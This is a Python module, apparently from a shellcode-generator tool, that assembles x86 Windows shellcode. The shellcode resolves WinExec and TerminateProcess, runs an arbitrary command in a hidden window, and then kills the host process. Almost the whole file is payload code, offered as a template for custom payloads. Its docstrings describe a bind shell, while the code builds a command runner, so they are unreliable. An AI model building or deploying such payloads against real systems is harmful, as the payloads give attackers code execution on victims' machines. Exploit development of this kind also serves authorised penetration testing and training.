"""Bring-your-own-shellcode example for ``shellcoder-v2.py --custom``.

This wrapper demonstrates the custom-module contract while reusing the
educational bind-shell builder as a starting point for further changes.
"""

from shellcode.payload_utils import (
  flatten_asm,
  format_shellcode_asm,
)
from shellcode.push_string import push_string
from shellcode.shellcode_helper import ShellcodeHelper

def winexec_shellcode(cmd, bad_bytes=None):
  """Return bind-shell assembly using the standard custom-module signature.

  """
  var = ShellcodeHelper(bad_bytes=bad_bytes)

  # Add functions
  f_winexec = "WinExec" # kernel32.dll
  f_term_process = "TerminateProcess" # kernel32.dll

  for function_name in (
        f_winexec,
        f_term_process
    ):
        var.add(function_name)

  # Add variables as needed

  v_command = "winexec_command"
  var.add(v_command)

  asm = [
    "start:",
    var.get_esp_setup()                    , # reserve scratch space for variables and temporary structures
    var.get_clear_variables()              , # zero the stack-backed variable area
    var.get_common_shellcode()             , # locate kernel32 and bootstrap resolver helpers

    # Directly after the common shellcode, the find function routine will look in kernel32.dll until the
    # next library is loaded
    "   resolve_symbols_kernel32:         ",
    var.find_function(f_term_process)      ,
    var.find_function(f_winexec),
    "   create_command_string:",
    push_string(cmd, target_reg="esi"),
    var.write_var(v_command, reg_src="esi"),
    "   call_win_exec:",
    "   xor eax, eax  ",
    "   push eax",
    var.push_var_value(v_command, "ebx"),
    var.call_function(f_winexec),
    "   exec_shellcode:                   ",  # terminate the original thread/process context after the child is created
        "       xor ecx, ecx             ;",
        "       push ecx                 ;",
        "       push 0xffffffff          ;",
        var.call_function(f_term_process),
  ]
  return format_shellcode_asm("\n".join(flatten_asm(asm)))
